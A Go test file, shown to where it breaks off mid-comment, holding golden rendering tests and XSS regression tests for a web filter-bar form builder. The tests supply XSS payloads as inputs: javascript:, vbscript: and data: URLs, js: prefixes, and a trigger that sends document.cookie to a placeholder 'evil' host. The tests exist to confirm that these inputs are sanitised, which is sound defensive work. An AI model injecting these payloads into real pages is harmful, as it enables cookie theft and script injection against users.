package filterbar_test

// filterbar_test.go — golden tests for the filterbar builder package.
//
// Every test case is byte-identical to the historical FilterBar conformance
// fixtures and to the FilterBar XSS cases that lived in
// htmltmpl/renderer_security_sinks_test.go. These golden strings are now the
// sole oracle for FilterBar's wire shape — the view.FilterBar IR type was
// removed in Phase 2 of the IR-tier tidy-up and the filterbar builder
// self-renders to a view.RawHTML node.
//
// Rendering is done by calling filterbar.FilterBar(opts), then rendering the
// returned view.Node via the htmltmpl renderer. Assertions are byte-exact —
// the hard byte-identity gate.

import (
	"bytes"
	"context"
	"strings"
	"testing"

	"github.com/inxpired/hexago-runtime/i18n"
	"github.com/inxpired/hexago-runtime/view"
	"github.com/inxpired/hexago-runtime/view/filterbar"
	"github.com/inxpired/hexago-runtime/view/htmltmpl"
)

// filterbar_test.go — regression guards for the filterbar
// XSS/sink-parity drain.
//
// The theme is mirror-parity: filterbar's writeExtraAttrs and writeBehavior
// must apply the SAME sanitisers as the hardened htmltmpl reference renderer so
// a caller cannot smuggle a javascript:/js:-eval payload onto the <form>
// through the Attrs escape hatch or the typed HTMXBehavior fields, and the
// typed On map (the only sanctioned hx-on route) is emitted rather than dropped.
//
// NEGATIVE-CONTROL: the neutralisation tests FAIL on pre-fix code and PASS with
// the fix. Must never be deleted or weakened.

// filterBarAttrsHTML renders a FilterBar carrying the supplied Attrs.
func filterBarAttrsHTML(t *testing.T, attrs map[string]string) string {
	t.Helper()
	n := filterbar.FilterBar(filterbar.FilterBarOpts{Action: "/search", Attrs: attrs})
	rh, ok := n.(view.RawHTML)
	if !ok {
		t.Fatalf("FilterBar returned unexpected node type %T", n)
	}
	return rh.HTML
}

// filterBarBehaviorHTML renders a FilterBar carrying the supplied Behavior.
func filterBarBehaviorHTML(t *testing.T, b view.Behavior) string {
	t.Helper()
	n := filterbar.FilterBar(filterbar.FilterBarOpts{Action: "/search", Behavior: b})
	rh, ok := n.(view.RawHTML)
	if !ok {
		t.Fatalf("FilterBar returned unexpected node type %T", n)
	}
	return rh.HTML
}

// =============================================================================
// URL-bearing Attrs (hx-get/href/…) routed through safeHref
// =============================================================================

func TestFilterBarAttrsURLBearingSanitised(t *testing.T) {
	cases := []struct {
		name string
		key  string
		val  string
	}{
		{"hx-get javascript:", "hx-get", "javascript:alert(document.cookie)"},
		{"hx-post javascript:", "hx-post", "javascript:steal()"},
		{"hx-push-url data:", "hx-push-url", "data:text/html,<script>alert(1)</script>"},
		{"href javascript:", "href", "javascript:alert(1)"},
		{"src vbscript:", "src", "vbscript:msgbox(1)"},
		{"action javascript:", "action", "javascript:alert(1)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarAttrsHTML(t, map[string]string{tc.key: tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "javascript:") || strings.Contains(lower, "vbscript:") ||
				strings.Contains(lower, "data:text/html") {
				t.Errorf("URL-bearing Attrs %q value not sanitised (issue #3244); got: %s", tc.key, got)
			}
			if !strings.Contains(got, tc.key+`="#"`) {
				t.Errorf("URL-bearing Attrs %q not neutralised to # (issue #3244); got: %s", tc.key, got)
			}
		})
	}
}

// Positive control: a safe URL in a URL-bearing Attrs key passes through.
func TestFilterBarAttrsURLBearingSafePassthrough(t *testing.T) {
	got := filterBarAttrsHTML(t, map[string]string{"hx-get": "/list?page=2"})
	if !strings.Contains(got, `hx-get="/list?page=2"`) {
		t.Errorf("safe hx-get URL was altered (issue #3244); got: %s", got)
	}
}

// =============================================================================
// formaction / srcdoc name-blocked
// =============================================================================

func TestFilterBarDangerousAttrNamesDropped(t *testing.T) {
	cases := []struct {
		name string
		key  string
		val  string
	}{
		{"formaction", "formaction", "javascript:alert(1)"},
		{"FORMACTION uppercase", "FORMACTION", "javascript:alert(1)"},
		{"srcdoc", "srcdoc", "<script>alert(1)</script>"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarAttrsHTML(t, map[string]string{tc.key: tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, strings.ToLower(tc.key)+`=`) {
				t.Errorf("dangerous attr name %q survived (issue #3245); got: %s", tc.key, got)
			}
			if strings.Contains(lower, "javascript:") || strings.Contains(got, "<script>") {
				t.Errorf("dangerous attr %q payload survived (issue #3245); got: %s", tc.key, got)
			}
		})
	}
}

// =============================================================================
// srcset routed through safeSrcset (per-candidate safeHref)
// =============================================================================

func TestFilterBarAttrsSrcsetSanitised(t *testing.T) {
	got := filterBarAttrsHTML(t, map[string]string{
		"srcset": "javascript:alert(1) 1x, https://safe.example/img.jpg 2x",
	})
	lower := strings.ToLower(got)
	if strings.Contains(lower, "javascript:") {
		t.Errorf("srcset javascript: candidate survived (issue #3247); got: %s", got)
	}
	// The safe candidate must survive; the dangerous one is neutralised to #.
	if !strings.Contains(got, "https://safe.example/img.jpg 2x") {
		t.Errorf("srcset safe candidate lost (issue #3247); got: %s", got)
	}
	if !strings.Contains(got, "# 1x") {
		t.Errorf("srcset dangerous candidate not neutralised to '# 1x' (issue #3247); got: %s", got)
	}
}

// =============================================================================
// hx-vars name-blocked; hx-request "js:" value-sanitised (Attrs path)
// =============================================================================

func TestFilterBarHxVarsDropped(t *testing.T) {
	for _, key := range []string{"hx-vars", "HX-VARS", "data-hx-vars"} {
		t.Run(key, func(t *testing.T) {
			got := filterBarAttrsHTML(t, map[string]string{key: "alert(document.cookie)"})
			if strings.Contains(strings.ToLower(got), "hx-vars") {
				t.Errorf("hx-vars survived (issue #3226); got: %s", got)
			}
			if strings.Contains(got, "alert(") {
				t.Errorf("hx-vars payload survived (issue #3226); got: %s", got)
			}
		})
	}
}

func TestFilterBarHxRequestJSPrefixNeutralised(t *testing.T) {
	got := filterBarAttrsHTML(t, map[string]string{"hx-request": "js:{timeout: steal()}"})
	if strings.Contains(strings.ToLower(got), "js:") {
		t.Errorf("hx-request js: prefix survived (issue #3226); got: %s", got)
	}
	if !strings.Contains(got, `hx-request="{}"`) {
		t.Errorf("hx-request not neutralised to {} (issue #3226); got: %s", got)
	}
	// Positive control: a plain JSON hx-request config passes through.
	got2 := filterBarAttrsHTML(t, map[string]string{"hx-request": `{"timeout": 100}`})
	if !strings.Contains(got2, "100") {
		t.Errorf("plain JSON hx-request value not preserved (issue #3226); got: %s", got2)
	}
}

// =============================================================================
// BOM / zero-width prefixed "js:" in hx-vals neutralised (Cf strip)
// =============================================================================

func TestFilterBarHxValsBOMPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name string
		val  string
	}{
		{"BOM + js:", "\ufeffjs:alert(1)"},
		{"ZWSP + js:", "\u200bjs:alert(1)"},
		{"BOM + javascript:", "\ufeffjavascript:alert(1)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarAttrsHTML(t, map[string]string{"hx-vals": tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "js:alert") || strings.Contains(lower, "javascript:alert") {
				t.Errorf("BOM/ZWSP-prefixed js: survived (issue #3295); got: %q", got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("BOM/ZWSP-prefixed value not neutralised to {} (issue #3295); got: %q", got)
			}
		})
	}
}

// =============================================================================
// typed HTMXBehavior URL fields routed through safeHref
// =============================================================================

func TestFilterBarBehaviorURLFieldsSanitised(t *testing.T) {
	cases := []struct {
		name     string
		behavior view.HTMXBehavior
		attr     string
	}{
		{"Get", view.HTMXBehavior{Get: "javascript:alert(document.cookie)"}, "hx-get"},
		{"Post", view.HTMXBehavior{Post: "javascript:steal()"}, "hx-post"},
		{"Put", view.HTMXBehavior{Put: "javascript:alert(1)"}, "hx-put"},
		{"Delete", view.HTMXBehavior{Delete: "javascript:alert(1)"}, "hx-delete"},
		{"PushURL", view.HTMXBehavior{Get: "/x", PushURL: "javascript:alert(1)"}, "hx-push-url"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarBehaviorHTML(t, tc.behavior)
			if strings.Contains(strings.ToLower(got), "javascript:") {
				t.Errorf("Behavior.%s javascript: survived (issue #3246); got: %s", tc.name, got)
			}
			if !strings.Contains(got, tc.attr+`="#"`) {
				t.Errorf("Behavior.%s not neutralised to # (issue #3246); got: %s", tc.name, got)
			}
		})
	}
}

// =============================================================================
// typed HTMXBehavior.Vals / .Trigger routed through the sanitisers
// =============================================================================

func TestFilterBarBehaviorValsTriggerSanitised(t *testing.T) {
	got := filterBarBehaviorHTML(t, view.HTMXBehavior{
		Get:     "/list",
		Vals:    "js:{token: document.cookie}",
		Trigger: "click[fetch('//evil/'+document.cookie)]",
	})
	if strings.Contains(strings.ToLower(got), "js:{") {
		t.Errorf("typed Behavior.Vals js: prefix survived (issue #3251); got: %s", got)
	}
	if !strings.Contains(got, `hx-vals="{}"`) {
		t.Errorf("typed Behavior.Vals not neutralised to {} (issue #3251); got: %s", got)
	}
	if strings.Contains(got, "[fetch(") {
		t.Errorf("typed Behavior.Trigger bracket filter survived (issue #3251); got: %s", got)
	}
	if !strings.Contains(got, `hx-trigger="click"`) {
		t.Errorf("typed Behavior.Trigger event name not preserved (issue #3251); got: %s", got)
	}
}

// =============================================================================
// typed HTMXBehavior.On map emitted as hx-on:<event> (was dropped)
// =============================================================================

func TestFilterBarBehaviorOnEmitted(t *testing.T) {
	got := filterBarBehaviorHTML(t, view.HTMXBehavior{
		Get:    "/search",
		Target: "#results",
		On: map[string]string{
			"htmx:after-request":  "console.log('done')",
			"htmx:before-request": "spinnerOn()",
		},
	})
	for _, key := range []string{"hx-on:htmx:after-request=", "hx-on:htmx:before-request="} {
		if !strings.Contains(got, key) {
			t.Errorf("typed On entry %q was dropped by writeBehavior (issue #3302); got: %s", key, got)
		}
	}
	// The scalar fields still emit alongside On.
	if !strings.Contains(got, `hx-get="/search"`) || !strings.Contains(got, `hx-target="#results"`) {
		t.Errorf("scalar Behavior fields lost when On present (issue #3302); got: %s", got)
	}
	// Sorted order: after-request precedes before-request.
	if strings.Index(got, "hx-on:htmx:after-request") >= strings.Index(got, "hx-on:htmx:before-request") {
		t.Errorf("On entries not emitted in sorted order (issue #3302); got: %s", got)
	}
}

// TestFilterBarBehaviorOnOnly confirms IsZero=false when only On is set, so a
// Behavior with just On entries still emits them (previously fully dropped).
func TestFilterBarBehaviorOnOnly(t *testing.T) {
	got := filterBarBehaviorHTML(t, view.HTMXBehavior{
		On: map[string]string{"click": "doThing()"},
	})
	if !strings.Contains(got, `hx-on:click="doThing()"`) {
		t.Errorf("On-only Behavior did not emit hx-on:click (issue #3302); got: %s", got)
	}
}

// =============================================================================
// Positive control — a safe live-filter Behavior renders byte-stably
// =============================================================================

func TestFilterBarBehaviorSafePassthrough(t *testing.T) {
	got := filterBarBehaviorHTML(t, view.HTMXBehavior{
		Get: "/list", Target: "#results", Trigger: "change", Vals: `{"page": 1}`,
	})
	for _, want := range []string{`hx-get="/list"`, `hx-target="#results"`, `hx-trigger="change"`, `hx-vals="{&#34;page&#34;: 1}"`} {
		if !strings.Contains(got, want) {
			t.Errorf("safe Behavior field %q not preserved verbatim; got: %s", want, got)
		}
	}
}

// renderFragment renders n inside a view.Fragment and returns the HTML.
func renderFragment(t *testing.T, n view.Node) string {
	t.Helper()
	var buf bytes.Buffer
	if err := htmltmpl.New().RenderFragment(context.Background(), &buf,
		view.Fragment{Children: []view.Node{n}},
	); err != nil {
		t.Fatalf("RenderFragment: %v", err)
	}
	return buf.String()
}

// stickyCSS is the expected sticky CSS string. It must stay byte-identical to
// the exported filterbar.StickyScopedCSS constant; inlining it here keeps the
// golden strings self-contained and pins the wire shape independently.
// the [data-theme="dark"] rule is included alongside the media query so
// the bar stays surface-appropriate when dark mode is driven by the studio's
// attribute toggle instead of OS preference.
const stickyCSS = "<style>.filterbar-sticky{position:sticky;top:0;z-index:10;" +
	"background:var(--filterbar-sticky-bg,#fafafa);}" +
	"@media(prefers-color-scheme:dark){" +
	".filterbar-sticky{background:var(--filterbar-sticky-bg,#18181b);}" +
	"}" +
	"[data-theme=\"dark\"] .filterbar-sticky{background:var(--filterbar-sticky-bg,#18181b);}" +
	"@media(max-width:" + view.MobileCollapseMaxWidth + "){" +
	".filterbar-sticky{position:static;}" +
	"}</style>"

// ─────────────────────────────────────────────────────────────────────────────
// Conformance fixture ports — every case from filterbarFixtures() + the six
// additional inline FilterBar/FilterField fixtures in view.Fixtures().
// ─────────────────────────────────────────────────────────────────────────────

// TestFilterBar_FieldText_Placeholder ports the "FilterBar FieldText input
// with placeholder" fixture from filterbarFixtures().
func TestFilterBar_FieldText_Placeholder(t *testing.T) {
	// Placeholder contains a UTF-8 ellipsis (U+2026): \xe2\x80\xa6
	placeholder := "Search\xe2\x80\xa6"
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Search", Type: view.FieldText, Placeholder: placeholder},
		},
	})
	got := renderFragment(t, node)

	const formOpen = `<form method="get" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700">`
	const submitBtn = `<button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button>`
	const input = `<input type="text" name="q" placeholder="Search` + "\xe2\x80\xa6" + `" aria-label="Search" class="rounded-lg border border-zinc-500 dark:border-zinc-400 bg-white dark:bg-zinc-800 text-zinc-900 dark:text-zinc-100 placeholder:text-zinc-500 dark:placeholder:text-zinc-400 px-3 py-2 text-sm shadow-sm focus-visible:border-primary-500 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 transition-colors duration-150 filterbar-input">`

	want := "<div>" + formOpen + input + submitBtn + "</form></div>"
	if got != want {
		t.Errorf("FilterBar FieldText with placeholder: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_FieldSelect_PreSelected ports the "FilterBar FieldSelect with
// pre-selected option" fixture from filterbarFixtures().
func TestFilterBar_FieldSelect_PreSelected(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:  "status",
				Label: "Status",
				Type:  view.FieldSelect,
				Options: []view.SelectOption{
					{Value: "active", Label: "Active"},
					{Value: "inactive", Label: "Inactive"},
				},
				Value: "active",
			},
		},
	})
	got := renderFragment(t, node)

	const formOpen = `<form method="get" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700">`
	const submitBtn = `<button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button>`
	selectHTML := `<select name="status" aria-label="Status" class="rounded-lg border border-zinc-500 dark:border-zinc-400 bg-white dark:bg-zinc-800 text-zinc-900 dark:text-zinc-100 placeholder:text-zinc-500 dark:placeholder:text-zinc-400 px-3 py-2 text-sm shadow-sm focus-visible:border-primary-500 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 transition-colors duration-150 pr-9 filterbar-select">` +
		`<option value="">All</option>` +
		`<option value="active" selected>Active</option>` +
		`<option value="inactive">Inactive</option>` +
		`</select>`

	want := "<div>" + formOpen + selectHTML + submitBtn + "</form></div>"
	if got != want {
		t.Errorf("FilterBar FieldSelect pre-selected: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_FieldCheckbox_PreChecked ports the "FilterBar FieldCheckbox
// pre-checked" fixture from filterbarFixtures().
func TestFilterBar_FieldCheckbox_PreChecked(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "remote", Label: "Remote only", Type: view.FieldCheckbox, Value: "true"},
		},
	})
	got := renderFragment(t, node)

	const formOpen = `<form method="get" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700">`
	const submitBtn = `<button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button>`
	checkboxHTML := `<label class="filterbar-bool flex items-center gap-2 cursor-pointer">` +
		`<input type="checkbox" name="remote" value="true" checked class="filterbar-bool-input">` +
		`<span class="text-sm text-zinc-700 dark:text-zinc-300">Remote only</span>` +
		`</label>`

	want := "<div>" + formOpen + checkboxHTML + submitBtn + "</form></div>"
	if got != want {
		t.Errorf("FilterBar FieldCheckbox pre-checked: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_BasicTextField_WithAction ports the inline "FilterBar basic
// text field" fixture from view.Fixtures() (the Fragment-wrapped variant with
// an Action and a Search… placeholder).
func TestFilterBar_BasicTextField_WithAction(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Action: "/projects",
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Search", Type: view.FieldText, Placeholder: "Search\xe2\x80\xa6"},
		},
	})
	got := renderFragment(t, node)

	want := `<div><form method="get" action="/projects" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700"><input type="text" name="q" placeholder="Search` + "\xe2\x80\xa6" + `" aria-label="Search" class="rounded-lg border border-zinc-500 dark:border-zinc-400 bg-white dark:bg-zinc-800 text-zinc-900 dark:text-zinc-100 placeholder:text-zinc-500 dark:placeholder:text-zinc-400 px-3 py-2 text-sm shadow-sm focus-visible:border-primary-500 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 transition-colors duration-150 filterbar-input"><button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button></form></div>`
	if got != want {
		t.Errorf("FilterBar basic text field with action: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_BehaviorAndAttrs ports the inline "FilterBar with Behavior
// and Attrs" fixture from view.Fixtures() (live-filter HTMX wiring).
func TestFilterBar_BehaviorAndAttrs(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Action: "/list",
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Search", Type: view.FieldText},
		},
		Behavior: view.HTMXBehavior{Get: "/list", Target: "#results", Trigger: "change"},
		Attrs:    map[string]string{"data-live": "true"},
	})
	got := renderFragment(t, node)

	want := `<div><form method="get" action="/list" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700" hx-get="/list" hx-target="#results" hx-trigger="change" data-live="true"><input type="text" name="q" aria-label="Search" class="rounded-lg border border-zinc-500 dark:border-zinc-400 bg-white dark:bg-zinc-800 text-zinc-900 dark:text-zinc-100 placeholder:text-zinc-500 dark:placeholder:text-zinc-400 px-3 py-2 text-sm shadow-sm focus-visible:border-primary-500 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 transition-colors duration-150 filterbar-input"><button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button></form></div>`
	if got != want {
		t.Errorf("FilterBar Behavior+Attrs: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_Sticky ports the inline "FilterBar sticky self-emits scoped
// CSS" fixture from view.Fixtures().
func TestFilterBar_Sticky(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Action: "/list",
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Search", Type: view.FieldText},
		},
		Sticky: true,
	})
	got := renderFragment(t, node)

	want := `<div><form method="get" action="/list" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700 filterbar-sticky">` +
		stickyCSS +
		`<input type="text" name="q" aria-label="Search" class="rounded-lg border border-zinc-500 dark:border-zinc-400 bg-white dark:bg-zinc-800 text-zinc-900 dark:text-zinc-100 placeholder:text-zinc-500 dark:placeholder:text-zinc-400 px-3 py-2 text-sm shadow-sm focus-visible:border-primary-500 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 transition-colors duration-150 filterbar-input"><button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button></form></div>`
	if got != want {
		t.Errorf("FilterBar sticky: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_FieldSearch ports the inline "FilterField FieldSearch"
// fixture from view.Fixtures().
func TestFilterBar_FieldSearch(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Search", Type: view.FieldSearch, Placeholder: "Find\xe2\x80\xa6"},
		},
	})
	got := renderFragment(t, node)

	want := `<div><form method="get" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700"><input type="search" name="q" placeholder="Find` + "\xe2\x80\xa6" + `" aria-label="Search" class="rounded-lg border border-zinc-500 dark:border-zinc-400 bg-white dark:bg-zinc-800 text-zinc-900 dark:text-zinc-100 placeholder:text-zinc-500 dark:placeholder:text-zinc-400 px-3 py-2 text-sm shadow-sm focus-visible:border-primary-500 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 transition-colors duration-150 filterbar-input"><button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button></form></div>`
	if got != want {
		t.Errorf("FilterBar FieldSearch: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_FieldRadio ports the inline "FilterField FieldRadio" fixture
// from view.Fixtures() (horizontal radio group with legend).
func TestFilterBar_FieldRadio(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:  "status",
				Label: "Status",
				Type:  view.FieldRadio,
				Value: "active",
				Options: []view.SelectOption{
					{Value: "active", Label: "Active"},
					{Value: "archived", Label: "Archived"},
				},
			},
		},
	})
	got := renderFragment(t, node)

	want := `<div><form method="get" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700"><fieldset class="filterbar-radio-group inline-flex flex-wrap gap-2"><legend class="sr-only">Status</legend><label class="filterbar-radio-item inline-flex items-center gap-1 cursor-pointer text-sm"><input type="radio" name="status" value="active" checked class="filterbar-radio-input"> Active</label><label class="filterbar-radio-item inline-flex items-center gap-1 cursor-pointer text-sm"><input type="radio" name="status" value="archived" class="filterbar-radio-input"> Archived</label></fieldset><button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button></form></div>`
	if got != want {
		t.Errorf("FilterBar FieldRadio: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_FieldRange ports the inline "FilterField FieldRange" fixture
// from view.Fixtures() (<input type="range"> with min/max/value).
func TestFilterBar_FieldRange(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "price", Label: "Max Price", Type: view.FieldRange, Min: "0", Max: "1000", Value: "500"},
		},
	})
	got := renderFragment(t, node)

	want := `<div><form method="get" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700"><input type="range" name="price" value="500" min="0" max="1000" aria-label="Max Price" class="filterbar-range"><button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button></form></div>`
	if got != want {
		t.Errorf("FilterBar FieldRange: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// TestFilterBar_FieldSelectMultiple ports the inline "FilterField FieldSelect
// multiple" fixture from view.Fixtures() (multi-select with no placeholder).
func TestFilterBar_FieldSelectMultiple(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:     "tags",
				Label:    "Tags",
				Type:     view.FieldSelect,
				Multiple: true,
				Options: []view.SelectOption{
					{Value: "go", Label: "Go"},
					{Value: "js", Label: "JavaScript"},
				},
			},
		},
	})
	got := renderFragment(t, node)

	want := `<div><form method="get" class="filter-bar filterbar flex flex-wrap items-center gap-3 p-4 rounded-lg bg-zinc-50 dark:bg-zinc-800 border border-zinc-200 dark:border-zinc-700"><select name="tags" aria-label="Tags" multiple class="rounded-lg border border-zinc-500 dark:border-zinc-400 bg-white dark:bg-zinc-800 text-zinc-900 dark:text-zinc-100 placeholder:text-zinc-500 dark:placeholder:text-zinc-400 px-3 py-2 text-sm shadow-sm focus-visible:border-primary-500 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 transition-colors duration-150 pr-9 filterbar-select"><option value="go">Go</option><option value="js">JavaScript</option></select><button type="submit" class="inline-flex items-center justify-center px-4 py-2 text-sm font-medium rounded-lg bg-zinc-100 text-zinc-900 dark:bg-zinc-700 dark:text-zinc-100 shadow-sm hover:bg-zinc-200 dark:hover:bg-zinc-600 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-primary-500 focus-visible:ring-offset-2 transition-colors duration-150 disabled:bg-zinc-200 disabled:text-zinc-400 disabled:shadow-none disabled:cursor-not-allowed disabled:hover:bg-zinc-200 filterbar-submit">Filter</button></form></div>`
	if got != want {
		t.Errorf("FilterBar FieldSelect multiple: output not byte-identical\n got: %s\nwant: %s", got, want)
	}
}

// ─────────────────────────────────────────────────────────────────────────────
// XSS / security sink tests — ports of the FilterBar cases from
// htmltmpl/renderer_security_sinks_test.go.
// ─────────────────────────────────────────────────────────────────────────────

// dangerousSchemes are the payloads that must be neutralised in URL sinks.
var dangerousSchemes = []string{
	"javascript:alert(1)",
	"JaVaScRiPt:alert(1)",
	"data:text/html,<script>alert(1)</script>",
	"vbscript:msgbox(1)",
}

// TestFilterBar_ActionXSS_DangerousSchemeNeutralised ports the
